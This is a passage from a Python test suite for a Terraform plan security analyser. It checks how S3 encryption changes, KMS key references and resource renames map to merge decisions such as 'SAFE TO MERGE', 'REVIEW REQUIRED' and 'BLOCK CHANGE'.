        {"address": f"{kind}.e", "type": kind, "name": "e", "change": {
            "actions": ["create"], "before": None, "after": {"bucket": "d"},
            "after_unknown": {"id": True, "rule": [{"bucket_key_enabled": True, default: [mask]}]}}},
        {"address": "aws_kms_key.k", "type": "aws_kms_key", "name": "k", "change": {
            "actions": key, "before": None, "after": {"enable_key_rotation": True}, "after_unknown": {}}}]
    data["configuration"] = {"root_module": {"resources": [
        {"address": f"{kind}.e", "mode": "managed", "type": kind, "name": "e", "expressions": {
            "rule": [{default: [{"kms_master_key_id": {"references": named}}]}]}}]}}
    data = reduce_plan(data) if reduced else data
    text = B + KEY % "k" + ENC % ("aws:kms", "kms_master_key_id = %s")
    (tmp_path / "main.tf").write_text(text % "aws_kms_key.k.arn", "utf-8")
    decision = plan_decision(data, tmp_path)
    assert decision.decision.value.startswith(expected), decision.headline
    if mask:   # the plan looks the same when the code picks another key
        assert plan_decision(data).decision.value == "REVIEW REQUIRED"
        for other in ('sort([aws_kms_key.k.arn, "arn:aws:kms:eu-west-1:999988887777:key/1"])[0]', "aws_kms_key.other.arn"):
            (tmp_path / "main.tf").write_text(text % other, "utf-8")
            assert plan_decision(data, tmp_path).decision.value == "REVIEW REQUIRED"


@pytest.mark.parametrize("reduced", [False, True])
def test_encryption_that_moves_to_a_bucket_with_a_similar_name(reduced):
    kind = "aws_s3_bucket_server_side_encryption_configuration"
    own = "arn:aws:kms:eu-west-1:111122223333:key/own"

    def side(bucket):
        return {"aws_s3_bucket.d": {"bucket": "d", "id": "d", "arn": "arn:aws:s3:::d"},
                "aws_kms_key.k": {"arn": own, "id": "own", "key_id": "own"},
                f"{kind}.e": {"bucket": bucket, "rule": [{"apply_server_side_encryption_by_default": [
                    {"sse_algorithm": "aws:kms", "kms_master_key_id": own}]}]}}

    data = plan(side("d-archive"))
    data["prior_state"] = {"values": plan(side("d"))["planned_values"]}
    data["configuration"] = {"root_module": {"resources": [   # bucket = "${aws_s3_bucket.d.id}-archive"
        {"address": f"{kind}.e", "mode": "managed", "type": kind, "name": "e", "expressions": {
            "bucket": {"references": ["aws_s3_bucket.d.id", "aws_s3_bucket.d"]}}}]}}
    assert plan_decision(reduce_plan(data) if reduced else data).decision.value == "REVIEW REQUIRED"


def _made(folder):
    folder.mkdir()
    return folder


def test_a_renamed_part_of_an_old_attack_path(tmp_path):
    text = (Path(__file__).parents[1] / "examples/vulnerable/main.tf").read_text("utf-8")
    for kind, old in (("aws_iam_role", "app"), ("aws_s3_bucket", "customer_data"), ("aws_instance", "web_server")):
        new = text.replace(f"{kind}.{old}.", f"{kind}.now.").replace(f'"{kind}" "{old}"', f'"{kind}" "now"')
        assert new != text
        moved = f"moved {{\n  from = {kind}.{old}\n  to = {kind}.now\n}}\n"
        diff, decision = result(_made(tmp_path / kind), text, new + moved)
        assert not diff.new_critical_paths and not diff.newly_reachable_sensitive, kind
        assert not diff.removed_attack_paths and decision.decision.value == "SAFE TO MERGE", decision.headline
        assert result(_made(tmp_path / f"{kind}-again"), text, new)[1].decision.value == "BLOCK CHANGE"
        # With another setting it can be another server or bucket.
        for number, (was, now) in enumerate((("ami ", "ebs_optimized = true\n  ami "), ('acme-customer-data', 'acme-customer-data-2'))):
            other = new.replace(was, now)
            if other != new:
                assert result(_made(tmp_path / f"{kind}-{number}"), text, other + moved)[1].decision.value == "BLOCK CHANGE"


@pytest.mark.parametrize("reduced", [False, True])
def test_unknown_encryption_only_in_the_older_field(reduced):
    kind = "aws_s3_bucket_server_side_encryption_configuration"
    default = "apply_server_side_encryption_by_default"
    bucket = {"aws_s3_bucket.d": {"bucket": "d", "id": "d", "arn": "arn:aws:s3:::d"}}
    data = plan({**bucket, f"{kind}.e": {"bucket": "d", "rule": [{default: [{"sse_algorithm": "aws:kms"}]}]}})
    assert plan_decision(data).decision.value.startswith("SAFE")
    data["proposed_unknown"] = {"root_module": {"resources": [
        {"address": f"{kind}.e", "mode": "managed", "type": kind, "name": "e",
         "values": {"rule": [{default: [{"kms_master_key_id": True}]}]}}]}}
    assert plan_decision(reduce_plan(data) if reduced else data).decision.value.startswith("REVIEW")
